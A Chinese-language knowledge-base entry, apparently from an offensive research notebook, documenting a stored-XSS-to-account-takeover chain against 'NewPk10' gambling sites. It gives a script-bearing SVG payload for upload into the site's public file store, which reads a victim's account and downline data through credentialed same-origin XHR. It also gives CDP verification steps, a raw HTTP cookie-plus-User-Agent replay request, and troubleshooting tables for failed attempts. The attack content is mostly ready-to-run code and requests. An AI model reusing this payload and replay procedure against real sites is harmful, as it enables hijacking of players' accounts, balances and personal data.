# NewPk10 系博彩站：会话模型实证（HttpOnly Cookie UserCode + UA）与 .svg 同源窃取 → 账户接管闭环

> 本条只承载「会话怎么承载 + 怎么被偷 + 怎么重放」这一层。
> 免人机验证开正式号见 kb#509；零充值号调代理接口见 kb#537；上传/匿名文件仓/源内执行见 kb#534。
> 本条纠正 kb#534 结尾的旧判断：「本域 <REDACTED> 为空 → SVG 读不到 Cid → 接管缺一级前提」。会话根本不靠 <REDACTED>。

## 1 会话模型（实测）

| 事实 | 回显依据 |
|---|---|
| 令牌是 Cookie `UserCode`，**HttpOnly** | 注册响应 `Set-Cookie: UserCode=<16hex>; HttpOnly; path=/` |
| 同一响应也下发 `UserName` Cookie | `Set-Cookie: UserName=<注册名>; HttpOnly` |
| 令牌另可由 `Cid` 查询参数等价使用 | `ac=GetUserInfo&Cid=<Cid>` 与带 Cookie 结果一致 |
| 第二因子是 **User-Agent**，逐字节比对 | 同 Cookie 换 UA 回 `{"UserId":0,"UserNick":"游客"}` |
| <REDACTED> 中无令牌 | 匿名导航 SVG 时 DOM 回填 `LSC=0 || CK=` |

推论：同源脚本读不到 HttpOnly Cookie（JS 侧 `document.cookie` 为空是对的），但**浏览器会自动把它带进同源请求**——所以「用同源 XHR 读接口」即可，不需要读 Cookie 本身。

## 2 前置

- 已按 kb#534 把带脚本的 `.svg` 上传进 `/UserFile/{YYYY-MM-DD}/{16hex}.svg` 并取到精确路径；
- 该路径匿名可 GET，回 `Content-Type: image/svg+xml`、`ACAO:*`、`ACAC:true`、无 XFO/CSP/nosniff（否则只能当内容托管，不能当窃取面）；
- 一条固定的 UA 贯穿：开号 → 上传 → 受害者浏览器 → 攻击者重放。UA 一换，会话立刻掉成游客。

## 3 投递载荷

<REDACTED> 的 `file` 字段（`filename=x.svg`，`Content-Type: image/svg+xml`）：

```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="d()">
<script><![CDATA[
function d(){
  var x=new XMLHttpRequest();
  x.open('GET','/NewPk10/Api.Aspx?ac=GetUserInfo',false);
  x.withCredentials=true;              // 关键：同源 XHR 默认不带凭据
  x.send();
  document.documentElement.setAttribute('data-exec','PWN');
  // 同理可再发 ac=GetTeamUser&Page=1 取下线台账；实际利用需把结果外带
}
]]></script>
</svg>
```

同源下 `withCredentials=true` 会携带 HttpOnly 的 `UserCode`；返回体落在脚本内，可继续 XHR 外带。

## 4 受害者视角验证（数据窃取成立）

```
Network.setCookie {name:"UserCode", value:"<受害者Cookie>", domain:"<HOST>", httpOnly:true}
Page.navigate {url:"https://<HOST>/UserFile/<date>/<guid>.svg"}
```
DOM 回填：
```
<svg … onload="d()" data-exec="PWN">
  <div id="zz" data-r="API={"UserId":<受害者ID>,"UserNick":"…","Category":1,"Balance":"…","Points":…,"FastKey":"…"} ;; TEAM={"Total":…,…}">
```
要点：`data-exec` 出现说明脚本执行；`API`/`TEAM` 出现受害者自己的数据说明 Cookie 被同源携带。
对照：匿名（无 Cookie）打开同一 SVG → `data-exec` 照样出现，但 `UserId:0` —— 正好反证「有会话就读到会话本人」。

## 5 攻击者视角验证（账户接管闭环）

```
GET /NewPk10/Api.Aspx?ac=GetUserInfo HTTP/1.1
Host: <HOST>
User-Agent: <与受害者完全一致的 UA>
Cookie: UserName=<注册名>; UserCode=<受害者Cookie>
```
→ `{"UserId":<受害者ID>,"UserNick":"…","Category":1,"FastKey":"…",…}`（完整身份）

阴性对照（必做）：同一 Cookie 换 `User-Agent: curl/8` → `{"UserId":0,"UserNick":"游客",…}`。
两个方向都成立 = `UserCode` + `UA` 双因子已被完整获取 = 可在任意机器重建该会话。

## 6 判据速查

| 观察 | 结论 |
|---|---|
| 注册响应 `Set-Cookie: UserCode=…; HttpOnly` | 会话在 Cookie |
| CDP 注入 Cookie 后导航 SVG，`data-r` 里出现受害者 UserId/FastKey | 同源窃取成立 |
| 匿名导航 SVG，`data-r` 里 `UserId:0` | 对照正常（说明读的是「当前会话」而不是硬编码） |
| 新会话仅带 Cookie + 同 UA 取回非 0 UserId | 接管闭环成立 |
| 同 Cookie 换 UA 回 `UserId:0` | UA 是第二因子（不是漏洞否定，是必要条件） |

## 7 失败常见原因

| 现象 | 原因 |
|---|---|
| 带 Cookie 仍 `UserId:0` | UA 与服务端绑定的那条不一致（curl/python 默认头差异也算）；逐字节对齐 |
| 注入 Cookie 后仍 `UserId:0` | Cookie 域/端口对不上：换入口（同 IP 不同端口不共享文件仓与 Cookie 域） |
| `data-exec` 不出现 | SVG 被 CT 降级、或 CSP 生效（该域实测无）；确认取回响应的 `Content-Type: image/svg+xml` |
| 上传 `Status:2 无效的位图格式或不支持文件的格式` | 扩展名/魔数白名单；见 kb#534 扩展名矩阵 |
| 请求过于频繁 / Status:1 | 间隔 <3s 被节流，退避重试 |

## 8 证伪条件

任一成立即本条结论不成立：
- 注册响应头里没有 `UserCode` Cookie（该实例会话载体不同）；
- 注入 Cookie 导航 SVG 后 `data-r` 仍为空或 `UserId:0`（同源请求没带凭据）；
- 仅凭 `UserCode` + 同 UA 新会话回不到受害者 UserId。

实测三项全反（Cookie 下发、`data-exec=PWN1170B` 回填受害者身份、新会话直回受害者 UserId）。

## 9 边界与合规

- 仅在本域自有测试号上验证；未覆写他人文件、未充值、未下注、未改动任何真实用户数据。
- 拿到真实玩家 UserCode 后能做该账号的一切（查资金/改资料/代下注）——实际运营中属高风险；用于验证时只需 `GetUserInfo` 读一次身份即可收手。